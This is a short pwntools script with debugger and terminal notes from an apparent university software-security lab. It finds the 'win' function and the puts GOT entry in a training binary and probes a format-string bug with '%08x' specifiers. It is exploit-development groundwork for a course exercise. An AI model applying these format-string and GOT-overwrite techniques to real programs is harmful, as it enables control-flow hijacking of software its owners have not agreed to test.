from pwn import *

PROG_NAME = "07_call_functions"

elf = ELF(PROG_NAME)
win_address = elf.symbols['win']
puts_address = elf.got['puts']

"""
pwndbg> p win
$1 = {void ()} 0x8049216 <win>


ssof@bullseye:~/documents/ISt/P2-Software_Security/ist1104145/lab7/help/calling_functions_again$ python find_address_puts.py 
[*] '/home/ssof/documents/ISt/P2-Software_Security/ist1104145/lab7/help/calling_functions_again/07_call_functions'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
    Debuginfo:  Yes

ssof@bullseye:~/documents/ISt/P2-Software_Security/ist1104145/lab7/help/calling_functions_again$ ./07_call_functions 
AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x
AAAA.ff87e85c.0000007f.0804926a.00000000.f63d4e2e.f7f0ec28.41414141.3830252e
Bye!
"""